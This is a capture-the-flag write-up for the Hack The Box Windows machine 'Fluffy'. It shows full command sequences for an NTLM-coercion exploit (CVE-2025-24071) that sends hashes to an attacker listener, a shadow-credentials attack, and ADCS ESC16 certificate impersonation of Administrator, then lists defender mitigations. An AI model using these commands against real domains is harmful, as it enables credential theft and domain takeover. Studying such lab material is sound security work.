---
aliases: ["/writeups/htb-fluffy/"]
title: "HTB — Fluffy"
date: 2026-11-22
side: "red"
summary: "A writable IT share plus CVE-2025-24071 coerces an NTLM hash from a user, shadow credentials over a service-accounts group recover a WinRM account, and an ADCS CA with the security extension disabled (ESC16) lets a UPN swap mint an Administrator certificate."
tags: ["htb-machine", "active-directory", "adcs", "esc16", "shadow-credentials", "cve-2025-24071"]
---
**Box:** Fluffy &nbsp;·&nbsp; **OS:** Windows (AD / `fluffy.htb`) &nbsp;·&nbsp; **Difficulty:** Easy &nbsp;·&nbsp; **IP:** 10.129.103.2

Fluffy is an assumed-breach AD box (you start with low-priv creds) that chains three modern techniques: an NTLM-coercion CVE in Explorer's handling of `.library-ms` files, a shadow-credentials attack across a service-account group, and ADCS **ESC16** — a CA globally missing the strong-mapping security extension. The finish is a certificate issued *as Administrator*.

## Enumeration

Starting with `j.fleischman : J0elTHEM4n1990!`, SMB shows a writable `IT` share, and LDAP confirms an ADCS enrollment server is present:

```bash
nxc smb fluffy.htb -u j.fleischman -p 'J0elTHEM4n1990!' --shares
# IT   READ,WRITE
nxc ldap fluffy.htb -u j.fleischman -p 'J0elTHEM4n1990!' -M adcs
# Found PKI Enrollment Server: DC01.fluffy.htb  (fluffy-DC01-CA)
```

{{< figure src="01-bloodhound.png" alt="Initial BloodHound view for j.fleischman" caption="BloodHound from j.fleischman — no obvious direct path, so the writable IT share is the lever." >}}

The `IT` share holds an `Upgrade_Notice.pdf` referencing recently-disclosed CVEs — and because the share is writable, it's a drop point for an NTLM-coercion payload.

## Foothold — CVE-2025-24071 → p.agila

**CVE-2025-24071** abuses how Windows Explorer processes a `.library-ms` file inside an archive: merely browsing the extracted folder triggers an NTLM authentication to an attacker-controlled host. Dropping a crafted archive into the `IT` share (which a user evidently browses) and listening with Responder captures `p.agila`'s NTLMv2:

```bash
python3 poc.py test 10.10.14.252           # build the .library-ms zip
smbclient '//fluffy.htb/IT' -U 'j.fleischman%...' -c 'put exploit.zip'
sudo responder -I tun0
# [SMB] NTLMv2-SSP Username : FLUFFY\p.agila
```

Cracking the captured hash yields `p.agila : prometheusx-303` — valid, but with no WinRM.

{{< figure src="02-service-accounts.png" alt="BloodHound path from p.agila to the service accounts group" caption="p.agila can write to the service accounts group — the pivot to a shell-capable account." >}}

## Lateral movement — shadow credentials → winrm_svc

`p.agila` can add itself to **service accounts**, and that group has `GenericWrite` over its members (including `winrm_svc`). That's a textbook **shadow-credentials** setup: add a Key Credential to `winrm_svc`, authenticate with the generated certificate, and recover its NT hash:

```bash
bloodyAD -u p.agila -p prometheusx-303 -d fluffy.htb --host dc01.fluffy.htb \
  add groupMember 'service accounts' p.agila
certipy-ad shadow auto -u p.agila@fluffy.htb -p prometheusx-303 -account winrm_svc
# NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
evil-winrm -i dc01.fluffy.htb -u winrm_svc -H 33bd09dcd697600edf6b3a7af4875767
# user.txt
```

## Privilege escalation — ADCS ESC16

{{< figure src="03-esc16.png" alt="Certipy showing the ESC16 vulnerability on fluffy-DC01-CA" caption="fluffy-DC01-CA has the security extension disabled globally — ESC16." >}}

The same group membership gives control over `ca_svc` (a member of `Cert Publishers`, able to enroll). Certipy flags the CA as **ESC16**: the `szOID_NTDS_CA_SECURITY_EXT` security extension is disabled globally, so issued certificates carry no strong mapping to their subject. That means a certificate's UPN alone decides who it authenticates as.

Using `GenericWrite` over `ca_svc`, set its UPN to `administrator`, enroll a certificate (which comes back bound to `administrator`), restore the UPN, and authenticate with the cert to recover the Administrator hash:

```bash
certipy-ad account -u winrm_svc@fluffy.htb -hashes 33bd...5767 -user ca_svc -upn administrator update
certipy-ad req -u ca_svc -hashes ca0f...98c8 -dc-ip 10.129.232.88 -target dc01.fluffy.htb -ca fluffy-DC01-CA -template User
certipy-ad account -u winrm_svc@fluffy.htb -hashes 33bd...5767 -user ca_svc -upn ca_svc@fluffy.htb update
certipy-ad auth -dc-ip 10.129.232.88 -pfx administrator.pfx -u administrator -domain fluffy.htb
# Got hash for 'administrator@fluffy.htb'
evil-winrm -i dc01.fluffy.htb -u administrator -H 8da83a3fa618b6e3a00e93f676c92a6e
# root.txt
```

## What a defender should have caught

- **A writable share that users browse (CVE-2025-24071).** Combining write access with a coercion CVE turns "a user opened a folder" into stolen credentials. Patch the `.library-ms` handling, block outbound SMB/NTLM to the internet, and don't give broad write access to shares staff open routinely.
- **Service accounts that can rewrite each other.** `GenericWrite` across a service-account group enables shadow credentials and UPN abuse. Tighten those ACLs; service accounts should not hold write over one another.
- **ESC16 — strong mapping disabled on the CA.** With the security extension off, UPN spoofing lets any enrollable account impersonate anyone. Re-enable `szOID_NTDS_CA_SECURITY_EXT`, enforce strong certificate mapping (KB5014754), and restrict enrollment rights.
- **No monitoring of certificate issuance.** A certificate issued with UPN `administrator` to a service account is a high-signal event — ADCS issuance logging and alerting would catch this chain at the last step.
